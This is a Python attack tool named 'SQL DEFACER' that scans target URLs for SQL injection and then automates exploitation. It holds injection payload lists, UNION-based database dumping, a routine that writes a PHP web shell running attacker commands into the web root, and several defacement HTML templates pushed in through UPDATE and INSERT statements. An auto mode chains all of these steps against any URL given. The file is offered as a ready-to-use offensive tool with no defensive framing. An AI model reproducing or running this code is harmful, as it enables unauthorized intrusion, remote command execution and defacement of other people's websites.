#!/usr/bin/env python3
"""
🔥 SQL DEFACER - SQL Injection + Website Defacer
One file, all features!
"""

import requests
import sys
import time
import re
import json
import argparse
from urllib.parse import urljoin, urlparse
from colorama import init, Fore, Style

# Init colorama
init(autoreset=True)

class SQLDefacer:
    def __init__(self):
        self.session = requests.Session()
        self.session.headers.update({
            'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36',
            'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8'
        })
        
        # Payloads
        self.payloads = {
            'error': ["'", "''", "' OR '1'='1", "' UNION SELECT null --", "' AND 1=1 --"],
            'union': ["' UNION SELECT null --", "' UNION SELECT null,null --", "' UNION SELECT 1,2,3 --"],
            'dump': ["' UNION SELECT user(),database() --", "' UNION SELECT table_name FROM information_schema.tables --"],
            'shell': ["'; SELECT '<?php system($_GET[\\'cmd\\']); ?>' INTO OUTFILE '/var/www/html/shell.php' --"],
            'deface': ["'; UPDATE pages SET content='HACKED' WHERE id=1 --"]
        }
        
        # Deface templates
        self.deface_templates = {
            'basic': '''<!DOCTYPE html>
<html><head><title>HACKED</title><style>
body{background:#000;color:#f00;text-align:center;padding:100px;font-family:monospace;}
h1{font-size:3em;text-shadow:0 0 20px red;}
</style></head>
<body><h1>🚨 WEBSITE DEFACED 🚨</h1>
<p>Hacked by SQL-DEFACER</p></body></html>''',
            
            'matrix': '''<!DOCTYPE html>
<html><head><title>MATRIX HACKED</title><style>
*{margin:0;padding:0}body{background:#000;overflow:hidden}
canvas{position:fixed;top:0;left:0}
.content{position:absolute;z-index:1;color:#0f0;text-align:center;
top:50%;left:50%;transform:translate(-50%,-50%);font-family:monospace}
h1{color:#f00;font-size:4em;margin-bottom:30px;text-shadow:0 0 30px red}
</style></head>
<body><canvas id="matrix"></canvas>
<div class="content"><h1>SYSTEM BREACHED</h1>
<p>SQL Injection Vulnerability Exploited</p>
<p>All data has been compromised</p></div>
<script>
const canvas=document.getElementById('matrix');
const ctx=canvas.getContext('2d');
canvas.width=window.innerWidth;
canvas.height=window.innerHeight;
const chars="01";
const charArray=chars.split("");
const fontSize=14;
const columns=canvas.width/fontSize;
const drops=[];
for(let i=0;i<columns;i++) drops[i]=1;
function draw(){ctx.fillStyle="rgba(0,0,0,0.05)";
ctx.fillRect(0,0,canvas.width,canvas.height);
ctx.fillStyle="#0F0";ctx.font=fontSize+"px monospace";
for(let i=0;i<drops.length;i++){
const text=charArray[Math.floor(Math.random()*charArray.length)];
ctx.fillText(text,i*fontSize,drops[i]*fontSize);
if(drops[i]*fontSize>canvas.height&&Math.random()>0.975)drops[i]=0;
drops[i]++;}}setInterval(draw,35);
</script></body></html>''',
            
            'hacker': '''<!DOCTYPE html>
<html><head><title>HACKER MESSAGE</title><style>
@import url('https://fonts.googleapis.com/css2?family=Orbitron&display=swap');
body{margin:0;padding:0;background:#000;color:#0f0;
font-family:'Orbitron',monospace;height:100vh;display:flex;
align-items:center;justify-content:center;text-align:center}
.container{border:3px solid #f00;padding:40px;max-width:800px}
h1{color:#f00;font-size:3em;text-shadow:0 0 20px red;animation:glitch 1s infinite}
@keyframes glitch{0%{transform:translate(0)}50%{transform:translate(-5px,5px)}}
.terminal{background:#111;border:2px solid #0f0;padding:20px;margin:20px 0;
text-align:left;font-family:'Courier New',monospace}
</style></head>
<body><div class="container">
<h1>❌ SECURITY BREACH ❌</h1>
<div class="terminal">
<span style="color:#0f0">$ sqlmap --dbs --batch</span><br>
<span style="color:#0ff">[+] Database: target_db</span><br>
<span style="color:#0f0">$ python sql_deface.py --deface</span><br>
<span style="color:#0ff">[+] Website defaced successfully</span><br>
<span style="color:#f00">[!] Your security is inadequate</span>
</div>
<p>Fixed by: zamxs | Tool: SQL-DEFACER v1.0</p>
</div></body></html>'''
        }
    
    def banner(self):
        print(Fore.RED + """
╔══════════════════════════════════════════════════╗
║ ███████╗ ██████╗ ██╗      ██████╗ ███████╗███████╗║
║ ██╔════╝██╔═══██╗██║     ██╔════╝ ██╔════╝██╔════╝║
║ ███████╗██║   ██║██║     ██║  ███╗█████╗  █████╗  ║
║ ╚════██║██║   ██║██║     ██║   ██║██╔══╝  ██╔══╝  ║
║ ███████║╚██████╔╝███████╗╚██████╔╝███████╗███████╗║
║ ╚══════╝ ╚═════╝ ╚══════╝ ╚═════╝ ╚══════╝╚══════╝║
║           SQL INJECTION + DEFACE TOOL             ║
╚══════════════════════════════════════════════════╝
""")
    
    def check_sql(self, url):
        """Check SQL injection vulnerability"""
        print(Fore.YELLOW + f"[*] Testing: {url}")
        
        if '?' not in url:
            print(Fore.RED + "[-] No parameters found")
            return False, None
        
        base_url = url.split('?')[0]
        params = url.split('?')[1]
        param_dict = {}
        
        for param in params.split('&'):
            if '=' in param:
                key, value = param.split('=', 1)
                param_dict[key] = value
        
        for param, value in param_dict.items():
            print(Fore.CYAN + f"[*] Testing parameter: {param}")
            
            for payload in self.payloads['error']:
                test_value = value + payload
                test_params = param_dict.copy()
                test_params[param] = test_value
                
                test_url = base_url + '?' + '&'.join([f"{k}={v}" for k, v in test_params.items()])
                
                try:
                    response = self.session.get(test_url, timeout=10)
                    
                    sql_errors = [
                        'SQL syntax', 'mysql', 'database', 'syntax error',
                        'unclosed quotation', 'ORA-', 'PostgreSQL'
                    ]
                    
                    for error in sql_errors:
                        if error.lower() in response.text.lower():
                            print(Fore.GREEN + f"[+] SQL Injection FOUND!")
                            print(Fore.GREEN + f"[+] Parameter: {param}")
                            print(Fore.GREEN + f"[+] Payload: {payload}")
                            return True, param
                
                except:
                    continue
        
        return False, None
    
    def dump_database(self, url, vulnerable_param):
        """Dump database info"""
        print(Fore.YELLOW + "[*] Dumping database...")
        
        base_url = url.split('?')[0]
        params = url.split('?')[1]
        param_dict = {}
        
        for param in params.split('&'):
            if '=' in param:
                key, value = param.split('=', 1)
                param_dict[key] = value
        
        # Get database name
        payload = f"' UNION SELECT database(),user() --"
        param_dict[vulnerable_param] = param_dict.get(vulnerable_param, '') + payload
        test_url = base_url + '?' + '&'.join([f"{k}={v}" for k, v in param_dict.items()])
        
        try:
            response = self.session.get(test_url, timeout=10)
            print(Fore.CYAN + "[*] Database info extracted")
            
            # Simple extraction
            patterns = [r'(\w+_db|\w+_database)', r'Database: (\w+)']
            for pattern in patterns:
                match = re.search(pattern, response.text, re.IGNORECASE)
                if match:
                    db_name = match.group(1)
                    print(Fore.GREEN + f"[+] Database: {db_name}")
                    break
        
        except Exception as e:
            print(Fore.RED + f"[-] Error: {e}")
        
        return True
    
    def upload_shell(self, url, vulnerable_param):
        """Upload PHP shell"""
        print(Fore.YELLOW + "[*] Attempting to upload PHP shell...")
        
        php_shell = "<?php if(isset($_GET['cmd'])){system($_GET['cmd']);} ?>"
        payload = f"'; SELECT '{php_shell}' INTO OUTFILE '/var/www/html/shell.php' --"
        
        base_url = url.split('?')[0]
        params = url.split('?')[1]
        param_dict = {}
        
        for param in params.split('&'):
            if '=' in param:
                key, value = param.split('=', 1)
                param_dict[key] = value
        
        param_dict[vulnerable_param] = param_dict.get(vulnerable_param, '') + payload
        test_url = base_url + '?' + '&'.join([f"{k}={v}" for k, v in param_dict.items()])
        
        try:
            response = self.session.get(test_url, timeout=15)
            
            # Check if shell exists
            shell_url = url.replace(url.split('/')[-1], 'shell.php')
            shell_check = self.session.get(shell_url, timeout=10)
            
            if shell_check.status_code == 200:
                print(Fore.GREEN + f"[+] PHP SHELL UPLOADED!")
                print(Fore.GREEN + f"[+] Shell URL: {shell_url}")
                print(Fore.GREEN + f"[+] Usage: {shell_url}?cmd=whoami")
                return shell_url
        
        except:
            pass
        
        print(Fore.RED + "[-] Shell upload failed")
        return None
    
    def deface_website(self, url, vulnerable_param, template='basic'):
        """Deface website"""
        print(Fore.YELLOW + "[*] Defacing website...")
        
        deface_html = self.deface_templates.get(template, self.deface_templates['basic'])
        
        # Clean HTML for SQL
        deface_html_clean = deface_html.replace("'", "''").replace('"', '\"')
        
        # Try different SQL injection for deface
        payloads = [
            f"'; UPDATE pages SET content='{deface_html_clean}' WHERE id=1 --",
            f"'; UPDATE posts SET body='{deface_html_clean}' --",
            f"'; INSERT INTO content (title, body) VALUES ('HACKED', '{deface_html_clean}') --"
        ]
        
        base_url = url.split('?')[0]
        params = url.split('?')[1]
        param_dict = {}
        
        for param in params.split('&'):
            if '=' in param:
                key, value = param.split('=', 1)
                param_dict[key] = value
        
        for payload in payloads:
            param_dict[vulnerable_param] = param_dict.get(vulnerable_param, '') + payload
            test_url = base_url + '?' + '&'.join([f"{k}={v}" for k, v in param_dict.items()])
            
            try:
                response = self.session.get(test_url, timeout=15)
                
                # Check homepage
                homepage_url = '/'.join(url.split('/')[:3]) + '/'
                homepage = self.session.get(homepage_url, timeout=10)
                
                if 'HACKED' in homepage.text.upper() or 'DEFACED' in homepage.text.upper():
                    print(Fore.GREEN + f"[+] WEBSITE DEFACED SUCCESSFULLY!")
                    print(Fore.GREEN + f"[+] Visit: {homepage_url}")
                    return True
            
            except:
                continue
        
        print(Fore.RED + "[-] Deface failed")
        return False
    
    def auto_exploit(self, url):
        """Full auto exploit"""
        print(Fore.CYAN + f"[*] Starting auto-exploit on: {url}")
        
        # 1. Check SQL
        vulnerable, param = self.check_sql(url)
        
        if not vulnerable:
            print(Fore.RED + "[-] No SQL injection found")
            return
        
        print(Fore.GREEN + f"[+] SQL Injection found on parameter: {param}")
        
        # 2. Dump database
        self.dump_database(url, param)
        
        # 3. Upload shell
        shell = self.upload_shell(url, param)
        
        # 4. Deface
        self.deface_website(url, param, 'matrix')
        
        print(Fore.CYAN + "\n" + "="*50)
        print(Fore.CYAN + "EXPLOIT COMPLETE")
        print(Fore.CYAN + "="*50)
        print(Fore.GREEN + f"[+] Target: {url}")
        print(Fore.GREEN + f"[+] Parameter: {param}")
        
        if shell:
            print(Fore.GREEN + f"[+] Shell: {shell}")
        
        print(Fore.GREEN + f"[+] Website defaced: YES")
        print(Fore.CYAN + "="*50)

def main():
    parser = argparse.ArgumentParser(description='SQL DEFACER - SQL Injection + Deface Tool')
    parser.add_argument('-u', '--url', help='Target URL')
    parser.add_argument('--deface', action='store_true', help='Deface website')
    parser.add_argument('--dump', action='store_true', help='Dump database')
    parser.add_argument('--shell', action='store_true', help='Upload PHP shell')
    parser.add_argument('--auto', action='store_true', help='Full auto exploit')
    
    args = parser.parse_args()
    
    tool = SQLDefacer()
    tool.banner()
    
    if args.url:
        if args.auto:
            tool.auto_exploit(args.url)
        elif args.deface:
            vulnerable, param = tool.check_sql(args.url)
            if vulnerable:
                tool.deface_website(args.url, param)
        elif args.dump:
            vulnerable, param = tool.check_sql(args.url)
            if vulnerable:
                tool.dump_database(args.url, param)
        elif args.shell:
            vulnerable, param = tool.check_sql(args.url)
            if vulnerable:
                tool.upload_shell(args.url, param)
        else:
            # Interactive
            vulnerable, param = tool.check_sql(args.url)
            if vulnerable:
                print(Fore.GREEN + "[+] What to do?")
                print(Fore.CYAN + "1. Dump database")
                print(Fore.CYAN + "2. Upload shell")
                print(Fore.CYAN + "3. Deface website")
                print(Fore.CYAN + "4. Full auto")
                
                choice = input(Fore.YELLOW + "[?] Choice (1-4): ")
                
                if choice == '1':
                    tool.dump_database(args.url, param)
                elif choice == '2':
                    tool.upload_shell(args.url, param)
                elif choice == '3':
                    tool.deface_website(args.url, param)
                elif choice == '4':
                    tool.auto_exploit(args.url)
    
    else:
        print(Fore.RED + "[-] Please provide URL")
        print(Fore.YELLOW + "[*] Example: python sql_deface.py -u 'http://target.com/page.php?id=1' --auto")

if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        print(Fore.RED + "\n[-] Interrupted")
    except Exception as e:
        print(Fore.RED + f"[-] Error: {e}")
